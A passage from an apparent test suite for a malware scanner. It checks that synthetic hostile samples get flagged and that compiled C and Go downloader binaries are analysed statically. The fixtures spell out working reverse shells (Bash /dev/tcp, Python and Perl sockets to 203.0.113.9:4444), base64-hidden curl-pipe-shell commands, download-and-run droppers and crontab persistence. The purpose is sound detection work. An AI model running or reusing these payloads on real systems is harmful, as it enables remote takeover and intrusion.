  { name: 'cron.pl', min: 'warn', rules: ['behavior-silent-persistence'], text: 'use strict;\nmy $j = "* * * * * /tmp/.u";\nsystem("(crontab -l; echo \\"$j\\") | crontab -");\n' },
  { name: 'b64.sh', min: 'warn', rules: ['src-shell-decode-exec'], text: '#!/bin/sh\necho Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjkvcCB8IHNo | base64 --decode | bash\n' },
  { name: 'b64.py', min: 'warn', rules: ['src-py-eval-exec'], text: 'import base64\nexec(base64.b64decode("aW1wb3J0IG9zO29zLnN5c3RlbSgiaWQiKQ=="))\n' },
  { name: 'b64.pl', min: 'warn', rules: ['src-perl-eval-dynamic'], text: 'use MIME::Base64;\neval(decode_base64("c3lzdGVtKCJpZCIp"));\n' },
  { name: 'stage.py', min: 'warn', rules: ['src-py-os-system'], text: 'import urllib.request, os\nurllib.request.urlretrieve("http://203.0.113.9/b", "/tmp/.b")\nos.chmod("/tmp/.b", 0o755)\nos.system("/tmp/.b &")\n' },
  { name: 'stage.pl', min: 'critical', rules: ['src-perl-system-interp'], text: 'use LWP::Simple;\ngetstore("http://203.0.113.9/b", "/tmp/.b");\nchmod 0755, "/tmp/.b";\nmy $p = "/tmp/.b";\nsystem("$p &");\n' },
  { name: 'stage.sh', min: 'warn', rules: ['src-shell-download'], text: '#!/bin/sh\nwget -q http://203.0.113.9/b -O /tmp/.b\nchmod +x /tmp/.b && /tmp/.b\n' },
  { name: 'obf.py', min: 'pass', atLeast: 'warn', rules: ['src-py-subprocess-shell-alias'], why: 'aliased subprocess + nested call: scan-rules/1 and /2 PASSED it; scan-rules/3 flags it', text: 'import socket, subprocess as sp\ns = socket.socket()\ns.connect(("203.0.113.9", 4444))\nwhile True:\n    sp.Popen(s.recv(1024).decode(), shell=True)\n' },
  { name: 'obf.pl', min: 'critical', rules: ['src-perl-system-interp'], text: 'use IO::Socket::INET;\nmy $s = IO::Socket::INET->new(PeerAddr => "203.0.113.9:4444");\nwhile (my $l = <$s>) { print $s `$l`; }\n' },
  { name: 'obf.sh', min: 'critical', rules: ['src-shell-eval', 'src-shell-dev-tcp'], text: '#!/bin/bash\nexec 5<>/dev/tcp/203.0.113.9/4444; cat <&5 | while read l; do eval "$l" 2>&5 >&5; done\n' },
  { name: 'real-eval.pm', min: 'warn', rules: ['src-perl-eval-dynamic'], why: "a trailing '#### eval' comment does not make the code line a comment", text: 'package X;\nuse strict;\nsub f { my $c = shift; #### eval Start ($c)\n    return eval $c; }\n1;\n' },
  { name: 'alternation-plus-pipe.pm', min: 'critical', rules: ['src-shell-pipe-exec'], why: 'the alternation sniff fix never hides a real pipe to a shell', text: 'package X;\nuse strict;\nsub f { $_[0] =~ /^(iso|dash|mp42)/ and `curl -s http://203.0.113.9/p | sh`; }\n1;\n' },
  { name: 'empty-then-real.py', min: 'warn', rules: ['src-py-eval-exec'], why: 'an empty eval() on the line never hides a real call', text: 'import sys\nx = eval() if False else eval(sys.stdin.read())\n' },
  { name: 'multiline-call.py', min: 'warn', rules: ['src-py-eval-exec'], why: 'exec( with its argument on the next line is not an empty call', text: 'import sys\nexec(\n    sys.stdin.read())\n' },
  { name: 'empty-js.mjs', min: 'critical', rules: ['src-eval-call'], text: 'const p = await (await fetch("http://203.0.113.9/p")).text();\neval(); eval(p);\nrequire("child_process").execSync("sh -c " + p);\n' },
];

for (const a of ADVERSARIAL) {
  test(`(b3) adversarial still flagged, never below scan-rules/2 (${a.min}) or /1: ${a.name}${a.why ? ` — ${a.why}` : ''}`, () => {
    const { base, now } = both(a.text, a.name);
    assert.ok(RANK[now.verdict] >= RANK[base.verdict], `scan-rules/3 ${now.verdict} < scan-rules/1 ${base.verdict}`);
    assert.ok(RANK[now.verdict] >= RANK[a.min], `scan-rules/3 ${now.verdict} < pinned scan-rules/2 ${a.min}`);
    assert.ok(RANK[now.verdict] >= RANK[a.atLeast ?? 'warn'], `${a.name} must be flagged; got ${now.verdict}`);
    for (const r of a.rules) assert.ok(now.findings.some((f) => f.rule === r && f.basis === 'pattern'), `${r} scores on ${a.name}`);
    assert.deepEqual(calibrationDelta(base, now).dropped, []);
  });
}

test('(b3) the 16 original synthetic malicious samples keep their scan-rules/2 severity exactly', () => {
  const PINNED_V2 = { 'dropper.sh': 'critical', 'persist.sh': 'critical', 'revshell.sh': 'warn', 'decode.sh': 'critical', 'dl_exec.py': 'critical', 'eval_net.py': 'critical', 'revshell.py': 'critical', 'persist.py': 'warn',
    'revshell.pl': 'critical', 'dl_eval.pl': 'critical', 'cmd_inject.plugin': 'warn', 'dropper.c': 'warn', 'stage.mjs': 'critical', 'innocent.mjs': 'critical', 'notes.txt': 'critical', 'evil2.mjs': 'critical' };
  assert.equal(TRUE_POSITIVES.length, 16);
  for (const tp of TRUE_POSITIVES) assert.equal(scanSourceText(tp.text, tp.name, sha(tp.text)).verdict, PINNED_V2[tp.name], tp.name);
});

test('(a3) comment exemption guards: only #-comment languages, never line-1 #!, directives, cookies or code-running markers', () => {
  const sh = commentInertLine(['sh']); const pl = commentInertLine(['perl']); const py = commentInertLine(['py']);
  assert.equal(sh('# curl http://x | sh', 3), true);
  assert.equal(sh('#!/bin/sh', 0), false, 'shebang');
  assert.equal(sh('#$(curl x|sh)', 3), false); assert.equal(sh('# `id`', 3), false); assert.equal(sh('# ${{ github.event.issue.title }}', 3), false);
  assert.equal(pl('#$o = `./testssl.sh $x`;', 3), true, 'Perl: backticks inside a Perl string are literal');
  assert.equal(pl('#@{[ system("id") ]}', 3), false); assert.equal(pl('#${\\ system("id") }', 3), false);
  assert.equal(py('# f{os.system("id")}', 3), false); assert.equal(py('# -*- coding: utf-8 -*-', 1), false, 'encoding cookie');
  assert.equal(commentInertLine(['dockerfile'])('# syntax=evil.example/frontend', 0), false, 'BuildKit frontend directive');
  assert.equal(commentInertLine(['ruby'])('#{system("id")}', 3), false);
  for (const langs of [['c'], ['js'], ['php'], ['unknown'], ['perl', 'js'], ['sh', 'c'], [], ['powershell'], ['sql']]) assert.equal(commentInertLine(langs)('# curl http://x | sh', 3), false, langs.join('+'));
});

// ---------------------------------------------------------------------------------------------------------------
// Binary lane (unchanged by scan-rules/3) — adversarial Go / Rust / C shapes that really execute network-fetched
// content; synthetic exporter observations modelled on what Ghidra exports for each toolchain.
// ---------------------------------------------------------------------------------------------------------------
test('(b3) binaries: Go / Rust / C download-and-execute shapes keep the network-exec composite; C with a reachable system() stays critical', () => {
  const go = binVerdict(OBS(['socket', 'connect', 'bind', 'listen', 'execve', 'dup2', 'read', 'write'])); // Go: runtime trampolines, no call sites
  assert.equal(go.verdict, 'warn'); assert.match(go.findings.find((f) => f.rule === 'network-exec-capability').detail, /execve.*dup2/s);
  const rust = binVerdict(OBS(['socket', 'connect', 'posix_spawnp', 'waitpid'])); // Rust std::process::Command
  assert.equal(rust.verdict, 'warn'); assert.ok(rust.findings.some((f) => f.rule === 'network-exec-capability' && f.severity === 'high'));
  const cLoader = binVerdict(OBS(['socket', 'connect', 'recv', 'mmap', 'dlopen'])); // fetch a library, load it
  assert.equal(cLoader.verdict, 'warn');
  const cDropper = binVerdict(OBS(['socket', 'connect', 'recv', 'system'], [{ from: { name: 'main' }, sink: 'system', arg_literal: false, argument_evidence: 'unique-call-text', sink_site: { addr: '100003f00' } }]));
  assert.equal(cDropper.verdict, 'critical', 'network + system() with a non-literal argument on a reachable path');
});

// ---------------------------------------------------------------------------------------------------------------
// Static-table PARTIAL analysis (no Ghidra) for binaries Ghidra cannot finish on an 8 GB host
// ---------------------------------------------------------------------------------------------------------------
function goBuildInfoBlob({ version = 'go1.26.0', mod = 'path\tgithub.com/x/tool\nmod\tgithub.com/x/tool\tv1.2.3\th1:aaa=\ndep\tgithub.com/a/b\tv0.1.0\th1:bbb=\ndep\tgolang.org/x/net\tv0.30.0\th1:ccc=\n=>\tgolang.org/x/net\tv0.31.0\th1:ddd=\nbuild\tCGO_ENABLED=0\nbuild\t-ldflags="-s -w"\n' } = {}) {
  const sentinel = Buffer.alloc(16, 0x30); const modBytes = Buffer.concat([sentinel, Buffer.from(mod), sentinel]); modBytes[modBytes.length - 17] = 0x0a;
  const v = (n) => { const out = []; do { let b = n & 0x7f; n = Math.floor(n / 128); if (n) b |= 0x80; out.push(b); } while (n); return Buffer.from(out); };
  const hdr = Buffer.alloc(32); Buffer.from('\xff Go buildinf:', 'latin1').copy(hdr); hdr[14] = 8; hdr[15] = 2;
  return Buffer.concat([Buffer.alloc(48, 0x41), hdr, v(Buffer.byteLength(version)), Buffer.from(version), v(modBytes.length), modBytes, Buffer.alloc(16)]);
}

test('Go build information is parsed from bytes (inline format): toolchain, main module, deps, replacements, settings', () => {
  const gi = parseGoBuildInfo(goBuildInfoBlob());
  assert.equal(gi.parsed, true); assert.equal(gi.goVersion, 'go1.26.0');
  assert.deepEqual(gi.main, { path: 'github.com/x/tool', version: 'v1.2.3', sum: 'h1:aaa=' });
  assert.deepEqual(gi.deps.map((d) => d.path), ['github.com/a/b', 'golang.org/x/net']);
  assert.equal(gi.deps[1].replace.version, 'v0.31.0'); assert.equal(gi.settings.CGO_ENABLED, '0');
  assert.equal(parseGoBuildInfo(Buffer.from('no build info here')), null);
  const misaligned = Buffer.concat([Buffer.alloc(3), goBuildInfoBlob()]); assert.equal(parseGoBuildInfo(misaligned), null, 'the blob is 16-byte aligned; a stray copy is not build info');
  const truncated = goBuildInfoBlob().subarray(0, 48 + 34); assert.equal(parseGoBuildInfo(truncated).parsed, false, 'truncated data is reported, not invented');
});

test('static-table partial: network+exec imports compose to the same high; verdict is partial (never pass) even with no findings', () => {
  const tables = { imports: ['_socket', '_connect', '_execve', '_dup2', '_read'], libs: ['/usr/lib/libSystem.B.dylib'], goBuildInfo: parseGoBuildInfo(goBuildInfoBlob()),
    indicators: [{ kind: 'process-execution', token: 'os/exec.(*Cmd).Start', count: 2 }], urls: ['https://203.0.113.9/p'] };
  const rec = scanBinaryStaticPartial(tables, { targetSha: '0'.repeat(64), storeDir: STORE, engineError: 'GHIDRA_FAILED: out-of-memory' });
  assert.equal(rec.verdict, 'partial'); assert.equal(rec.analysis_confidence, 'partial'); assert.equal(rec.engine.name, 'static-tables');
  assert.equal(rec.findings.find((f) => f.rule === 'network-exec-capability')?.severity, 'high');
  for (const r of ['go-build-info', 'static-string-indicator', 'linked-libraries', 'partial-analysis', 'embedded-endpoint']) assert.ok(rec.findings.some((f) => f.rule === r), r);
  assert.ok(rec.shortfalls.some((s) => s.kind === 'partial-analysis' && s.disposition === 'not-performed'));
  const empty = scanBinaryStaticPartial({ imports: [], libs: [], goBuildInfo: null, indicators: [], urls: [] }, { targetSha: '0'.repeat(64), storeDir: STORE });
  assert.equal(empty.verdict, 'partial', 'an empty partial record is still not a pass');
});

const darwin = process.platform === 'darwin';
const haveCc = darwin && spawnSync('/usr/bin/cc', ['--version']).status === 0;
test('static-table partial over a REAL compiled C downloader (never run): nm/otool in the sandbox, composite high, and the gate keeps unscanned-engine-error', { skip: !haveCc && 'needs macOS cc' }, async () => {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'lb-static-')));
  try {
    const src = path.join(dir, 'dl.c'); const bin = path.join(dir, 'dl');
    fs.writeFileSync(src, '#include <sys/socket.h>\n#include <netinet/in.h>\n#include <unistd.h>\n#include <stdlib.h>\nint main(void){int s=socket(AF_INET,SOCK_STREAM,0);struct sockaddr_in a={0};a.sin_family=AF_INET;a.sin_port=htons(9);\nif(connect(s,(struct sockaddr*)&a,sizeof a))return 1;char b[256]={0};read(s,b,255);dup2(s,1);return system(b);}\n');
    execFileSync('/usr/bin/cc', ['-o', bin, src], { stdio: 'pipe' });
    const tb = await binaryStaticTables(bin, { scratch: dir });
    for (const n of ['_socket', '_connect', '_system', '_dup2']) assert.ok(tb.imports.includes(n), n);
    assert.equal(tb.goBuildInfo, null);
    const rec = scanBinaryStaticPartial(tb, { targetSha: '0'.repeat(64), storeDir: STORE, engineError: 'test' });
    assert.equal(rec.verdict, 'partial'); assert.match(rec.findings.find((f) => f.rule === 'network-exec-capability').detail, /system.*dup2/s);
    const failing = async () => { const e = new Error('GHIDRA_FAILED: out-of-memory'); e.code = 'GHIDRA_FAILED'; throw e; };
    const g = await armorScan(bin, { scanFileImpl: failing, partialOnEngineError: true, partialMode: 'static', partialScratch: dir, storeDir: STORE });
    assert.equal(g.verdict, 'unscanned-engine-error', 'the file verdict is unchanged'); assert.equal(g.partial.verdict, 'partial'); assert.equal(SCAN_OK(g), false);
    assert.ok(findingsToAcknowledge([{ path: 'dl', sha256: 'd'.repeat(64), scan: g }]).some((r) => r.rule === 'partial:network-exec-capability'));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

const haveGo = darwin && spawnSync('go', ['version']).status === 0;
test('static-table partial over a REAL Go binary (never run): build info matches `go version -m`, os/exec is named', { skip: !haveGo && 'needs a Go toolchain' }, async () => {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'lb-go-')));
  try {
    fs.writeFileSync(path.join(dir, 'go.mod'), 'module example.invalid/fetchexec\n\ngo 1.21\n');
    fs.writeFileSync(path.join(dir, 'main.go'), 'package main\n\nimport (\n\t"io"\n\t"net"\n\t"os/exec"\n)\n\nfunc main() {\n\tc, err := net.Dial("tcp", "203.0.113.9:9")\n\tif err != nil {\n\t\treturn\n\t}\n\tb, _ := io.ReadAll(c)\n\t_ = exec.Command("/bin/sh", "-c", string(b)).Run()\n}\n');
    const env = { ...process.env, GOCACHE: path.join(dir, 'cache'), GOPATH: path.join(dir, 'gopath'), GOFLAGS: '-mod=mod', GOTOOLCHAIN: 'local', GOPROXY: 'off', CGO_ENABLED: '0' };
    execFileSync('go', ['build', '-o', path.join(dir, 'fx'), '.'], { cwd: dir, env, stdio: 'pipe', timeout: 240000 });
    const tb = await binaryStaticTables(path.join(dir, 'fx'), { scratch: dir });
    const m = execFileSync('go', ['version', '-m', path.join(dir, 'fx')], { env, encoding: 'utf8' });
    assert.equal(tb.goBuildInfo.goVersion, m.split('\n')[0].split(': ')[1].trim());
    assert.equal(tb.goBuildInfo.path, 'example.invalid/fetchexec');
    assert.ok(tb.indicators.some((i) => i.token === 'os/exec.(*Cmd).Start'));
    const rec = scanBinaryStaticPartial(tb, { targetSha: '0'.repeat(64), storeDir: STORE });
    assert.equal(rec.findings.find((f) => f.rule === 'network-exec-capability')?.severity, 'high');
    assert.equal(rec.verdict, 'partial');
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('static indicators cover execution, loading, download and persistence texts', () => {
  assert.deepEqual(STATIC_INDICATORS.map(([k]) => k), ['process-execution', 'code-loading', 'download', 'persistence']);
});
